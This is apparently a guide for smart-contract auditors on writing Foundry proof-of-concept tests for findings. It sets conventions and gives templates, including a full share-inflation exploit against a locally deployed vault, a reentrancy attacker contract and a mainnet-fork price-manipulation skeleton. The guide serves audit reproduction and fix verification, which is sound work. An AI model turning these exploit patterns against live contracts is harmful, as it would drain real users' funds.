# Foundry PoC templates and conventions

> Back to [SKILL.md](../SKILL.md). This page is written by 57blocks; Foundry usage follows the forge-std documentation; the invariant testing approach is adapted from mukul975/Anthropic-Cybersecurity-Skills@54a79883 skills/auditing-foundry-smart-contract-security (Apache-2.0) and pashov/skills@eacfc09b solidity-auditor (MIT, "without concrete numbers it is only a lead").

## Principles
1. **One PoC file per finding**: `test/poc/PoC_<ID>_<short-name>.t.sol`, contract name `PoC_<ID>`; do not modify `src/`.
2. **Steps map one-to-one to the report**: mark each step of the report's "exploit path" in the test with a `// Step N:` comment.
3. **Assert the impact, not the process**: finally assert attacker profit / victim loss / invariant broken / funds locked, and `console2.log` the concrete numbers.
4. **Minimal preconditions**: the attacker starts from zero balance (when capital is needed, use `deal` and state "obtainable via flash loan", or actually call a flash loan); do not use `vm.store`/`vm.etch` on the contract under test (except when simulating external dependencies, such as oracles).
5. **Include fix verification**: `test_fixed_*` should pass after patching (the attack reverts or is unprofitable).
6. **No network access, no broadcasting**: run only locally or on a fork; RPC URLs come from environment variables, never written into files; never use real private keys.
7. **A PoC verifies the audited code, it is not an attack tool**: it deploys the code under test locally (or reads it on a fork) and asserts the broken property. It does not replay published attack transactions, target the addresses of real users or deployments, or come as a script that could be pointed at a live chain.

## Template A: local deployment (most logic bugs)
```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.28;

import {Test, console2} from "forge-std/Test.sol";
import {Vault} from "src/Vault.sol";
import {MockERC20} from "test/mocks/MockERC20.sol";

contract PoC_EVM46_VaultInflation is Test {
    Vault vault;
    MockERC20 asset;
    address attacker = makeAddr("attacker");
    address victim   = makeAddr("victim");

    function setUp() public {
        asset = new MockERC20("USD", "USD", 6);
        vault = new Vault(asset);
        deal(address(asset), attacker, 10_001e6);   // can be provided by a flash loan
        deal(address(asset), victim,   10_000e6);
    }

    function test_exploit() public {
        // Step 1: attacker becomes the first depositor, depositing only 1 wei
        vm.startPrank(attacker);
        asset.approve(address(vault), type(uint256).max);
        vault.deposit(1, attacker);
        // Step 2: donate via direct transfer to inflate the price per share
        asset.transfer(address(vault), 10_000e6);
        vm.stopPrank();

        // Step 3: victim deposits normally
        vm.startPrank(victim);
        asset.approve(address(vault), type(uint256).max);
        uint256 victimShares = vault.deposit(10_000e6, victim);
        vm.stopPrank();

        // Step 4: attacker redeems everything
        vm.prank(attacker);
        vault.redeem(vault.balanceOf(attacker), attacker, attacker);

        // Impact
        assertEq(victimShares, 0, "victim got 0 shares");
        uint256 profit = asset.balanceOf(attacker) - 10_001e6;
        console2.log("attacker profit (USD 6dp):", profit);
        assertGt(profit, 0);
    }
}
```

## Template B: mainnet/testnet fork (oracles, DEXs, real tokens)
```solidity
contract PoC_W3_11_SpotPrice is Test {
    uint256 constant FORK_BLOCK = 21_000_000;          // pinned block, reproducible results
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC_URL"), FORK_BLOCK);
        // deploy the contract under test, or use the address already deployed on-chain
    }

    function test_exploit() public {
        // Step 1: obtain capital (flash loan or deal, and state the source)
        // Step 2: manipulate the price (swap on the real pool)
        // Step 3: call the function under test to profit
        // Step 4: restore the price and repay
        // assert + console2.log the profit (net of flash loan fees and swap losses)
    }
}
```
Run: `ETH_RPC_URL=... forge test --match-contract PoC_W3_11 -vvvv`.

## Template C: attacker contract (reentrancy, callbacks, hooks)
```solidity
contract Attacker {
    Target immutable t; uint256 count;
    constructor(Target _t) { t = _t; }
    function attack() external payable { t.deposit{value: msg.value}(); t.withdraw(msg.value); }
    receive() external payable { if (count++ < 5 && address(t).balance >= msg.value) t.withdraw(msg.value); }
    // ERC721: function onERC721Received(...) external returns (bytes4) { ...; return this.onERC721Received.selector; }
}
```

## Template D: invariant tests (prove "a protocol-level property is broken")
```solidity
contract Handler is Test {
    Vault v; MockERC20 a; uint256 public ghostDeposited;
    function deposit(uint256 amt) external { amt = bound(amt, 1, 1e30); deal(address(a), address(this), amt);
        a.approve(address(v), amt); v.deposit(amt, address(this)); ghostDeposited += amt; }
}
contract Invariants is Test {
    Handler h; Vault v;
    function setUp() public { /* deploy */ targetContract(address(h)); }
    function invariant_solvency() public view { assertGe(v.totalAssets(), v.convertToAssets(v.totalSupply())); }
}
```
Run: `forge test --match-test invariant_ -vvv`; in `foundry.toml` set `[invariant] runs = 256, depth = 50`.

## Cheatcode quick reference
| Purpose | Cheatcode |
|---|---|
| Call as an address | `vm.prank(a)` / `vm.startPrank(a)` |
| Give tokens/ETH | `deal(token, a, amt)` / `vm.deal(a, amt)` |
| Advance time/blocks | `vm.warp(ts)` / `vm.roll(n)` |
| Mock external return values | `vm.mockCall(feed, abi.encodeWithSelector(...), abi.encode(...))` |
| Expect revert | `vm.expectRevert(Err.selector)` |
| Sign | `(uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest)` (get pk with `makeAddrAndKey`) |
| Read storage (e.g. private variables) | `vm.load(addr, slot)` |

## Referencing the PoC in the report
```
Location: src/Vault.sol:88 (deposit)
Exploit path: see test/poc/PoC_EVM46_VaultInflation.t.sol Step 1–4
Impact: the victim's 10,000 USDC deposit receives 0 shares; the attacker nets ≈ 10,000 USDC
Reproduce: forge test --match-contract PoC_EVM46 -vvvv
```
